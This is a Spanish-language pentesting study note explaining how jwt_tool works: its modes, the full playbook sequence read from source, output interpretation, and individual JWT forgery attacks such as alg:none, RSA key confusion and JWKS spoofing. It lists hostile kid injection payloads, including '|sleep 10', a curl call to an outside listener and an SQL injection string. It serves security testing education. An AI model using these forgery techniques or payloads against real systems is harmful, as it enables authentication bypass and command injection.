---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - Authentication
Descripción: "Qué hace exactamente cada modo de jwt_tool, la secuencia completa del playbook leída del código y cómo se interpreta su salida"
Fecha de actualización: 2026-12-17
Nota previa: "[[00 - Introducción a jwt_tool y su configuración]]"
Nota siguiente: "[[02 - Forjar tokens con jwt_tool y leer su salida]]"
Area: "[[jwt_tool.base|jwt_tool]]"
---

`jwt_tool` tiene cuatro comportamientos según los argumentos que reciba, y confundirlos es la causa de la mitad de la frustración con la herramienta. <mark style="background: #ADCCFFA6;">Sin `-t` solo trabaja **en local** sobre el token; con `-t` lo envía contra un endpoint y evalúa la respuesta</mark>, que es donde está su valor real.

| Invocación | Qué hace |
| - | - |
| `jwt_tool <JWT>` | Decodifica y audita en local: claims, expiración, algoritmo, debilidades evidentes |
| `jwt_tool <JWT> -T` / `-I` / `-S` | Manipula y re-firma. Sigue siendo local: produce un token, no lo prueba |
| `jwt_tool -t <URL> ... -M <modo>` | **Escaneo**: lanza una batería de tokens contra el endpoint y reporta cuáles acepta |
| `jwt_tool <JWT> -X <ataque> -t <URL>` | Un ataque concreto contra el endpoint |

# El análisis local

```shell-session
$ python3 jwt_tool.py eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiaHRiLXN0ZG50Iiwi...
=====================
Decoded Token Values:
Token header values:
[+] alg = "HS256"
[+] typ = "JWT"
Token payload values:
[+] user = "htb-stdnt"
[+] isAdmin = False
[+] exp = 1711186044    ==> TIMESTAMP = 2024-03-23 08:27:24 (UTC)
[-] TOKEN IS EXPIRED!
```

Lo que hay que leer aquí, por orden: <mark style="background: #FFB86CA6;">el `alg` decide qué ataques aplican</mark> (`HS*` → crackeo del secreto; `RS*`/`ES*` → confusión de algoritmos y claves embebidas), la presencia de `jwk`, `jku`, `kid` o `x5c` en el header abre la familia de inyección de clave, y los claims del payload dicen qué merece la pena manipular. Un `isAdmin`, un `role` o un `sub` numérico son el objetivo.

# El escaneo: `-M`

El modo que justifica la herramienta. Cuatro valores, con los textos del propio `argparse`:

| `-M` | Qué hace |
| - | - |
| `pb` | *Playbook audit*: la batería ordenada de comprobaciones |
| `er` | Fuzz de los claims **existentes** para forzar errores |
| `cc` | Fuzz de claims **comunes** (`admin`, `role`, `isAdmin`…) |
| `at` | <mark style="background: #FFB86CA6;">*All Tests!* — los tres anteriores</mark> |

```shell-session
$ python3 jwt_tool.py -t https://target.htb/api/me \
      -rh "Authorization: Bearer eyJhbGciOi..." \
      -M at -cv "htb-stdnt" -rt 5
```

## Qué hace `pb` exactamente, paso a paso

La documentación no lo detalla, pero el código sí. <mark style="background: #8000E1A6;">Saber la secuencia importa porque permite interpretar la salida y reproducir a mano lo que dio positivo</mark>:

1. **Sin token.** Comprueba si el endpoint responde igual sin autenticación — a veces el hallazgo está aquí y no en el JWT.
2. **Firma rota.** Recorta los últimos 4 caracteres de la firma. El texto del propio código: *"This token was sent to check if the signature is being checked"*.
3. **Persistence check 1.** <mark style="background: #FF5582A6;">Reenvía el token **original y válido**</mark>, con la nota *"should always be valid"*.
4. **Claims reflejados.** Inyecta un valor en cada claim y busca si se refleja en la respuesta, lo que abre inyección a través del token.
5. **Persistence check 2.** El token original otra vez.
6. **Secreto HMAC débil** (solo si `alg` empieza por `HS`): crackeo contra `jwt-common.txt`.
7. **Contraseña en blanco** aceptada como secreto (`-X b`).
8. **Psychic signature** de ECDSA, `CVE-2022-21449` (`-X p`).
9. **Firma nula** (`-X n`).
10. **`alg:none`** en sus cuatro variantes: `none`, `None`, `NONE` y `nOnE` (`-X a`).
11. **Confusión de claves RSA** con la clave pública configurada (`-X k`).
12. **JWKS inyectado** inline en el header (`-X i`).
13. **JWKS suplantado** vía `jku` (`-X s`), usando `jwksloc` o, si está vacío, `jwksdynamic`.
14. **Batería sobre `kid`**: campo en blanco, `../../../../../../dev/null`, `/dev/null`, `/invalid_path`, `|sleep 10`, `| curl <listener>/RCE_in_kid` y `x' UNION SELECT '1';--`, cada uno firmado en consecuencia.

> [!important]+ Los *persistence checks* son el detalle que nadie aprovecha
> Los pasos 3 y 5 parecen relleno y son lo contrario. <mark style="background: #FF5582A6;">Si el token original **deja de funcionar** después de los intentos inválidos, la aplicación invalidó la sesión al detectar manipulación</mark>, y eso cambia la auditoría entera: todos los resultados posteriores son ruido, porque se evalúan contra una sesión ya muerta.
>
> Es también un hallazgo por sí mismo en ambos sentidos. Que la sesión se invalide es **buena** defensa y conviene anotarlo. Que no se invalide tras catorce intentos de forja consecutivos dice que no hay detección ninguna, lo que es relevante para la sección de monitorización del informe.

## Interpretar la salida

La herramienta imprime una línea por token enviado con el código de respuesta y el tamaño. Lo que se busca:

| Señal | Significado |
| - | - |
| Un token manipulado con el **mismo código y tamaño** que el original | <mark style="background: #FF5582A6;">Aceptado: hallazgo</mark> |
| Todos los tokens devuelven `200` con el mismo tamaño, el válido incluido | <mark style="background: #FFB8EBA6;">Falso positivo masivo: el endpoint no requiere autenticación o devuelve la página de login con `200`</mark> |
| La petición de `|sleep 10` tarda 10 segundos | Ejecución de comandos a través del `kid` |
| Llega tráfico al listener | SSRF o inyección vía `kid`/claims |

La segunda fila es la razón de ser de `-cv`. <mark style="background: #8000E1A6;">El *canary value* es una cadena que aparece en la respuesta **solo** cuando el token fue aceptado de verdad</mark> —tu nombre de usuario, un fragmento del panel autenticado— y sin ella la herramienta no distingue un `200` de éxito de un `200` que renderiza el formulario de login. Es el único argumento de la lista cuya ausencia convierte el escaneo en inútil.

> [!danger]+ Sin `-rt`, la herramienta no limita nada
> El límite de tasa por defecto en el código es `999999999`, es decir, **ninguno**. El modo `at` envía del orden de decenas de peticiones de autenticación tan rápido como pueda. <mark style="background: #FF5582A6;">Contra un login de producción eso es, en el mejor caso, un bloqueo de tu IP y, en el peor, un incidente de disponibilidad imputable a ti</mark>. `-rt 5` (cinco por segundo) es un valor razonable para un engagement; en bug bounty, más bajo todavía.

# Los ataques individuales: `-X`

| `-X` | Ataque | Requiere |
| - | - | - |
| `a` | `alg:none` y sus variantes | — |
| `n` | Firma nula | — |
| `b` | Contraseña en blanco como secreto | — |
| `p` | Psychic signature ECDSA (`CVE-2022-21449`) | Token `ES*` |
| `k` | Confusión RSA→HMAC | `-pk <public.pem>` |
| `s` | Suplantación de JWKS vía `jku` | `-ju <URL>` o `jwksloc` |
| `i` | JWKS inyectado inline en el header | — |

Se usan cuando el escaneo ya marcó algo y quieres el token concreto para reproducirlo en Burp, o cuando sabes de antemano qué probar. <mark style="background: #FFB8EBA6;">El flujo sensato es `-M at` primero y `-X` después</mark>, no al revés: el escaneo cuesta una invocación y dice cuál de los siete merece atención.

> [!info]+ Fuentes
> - [`jwt_tool` (ticarpi)](https://github.com/ticarpi/jwt_tool) · [wiki de metodología](https://github.com/ticarpi/jwt_tool/wiki/Attack-Methodology)
> - La secuencia completa del playbook, los textos de los *persistence checks*, las siete cargas del `kid` y el valor `DEFAULT_RATE_LIMIT = 999999999` están leídos de `jwt_tool.py` en `master` (función `scanModePlaybook`), no de la documentación, que no los enumera.
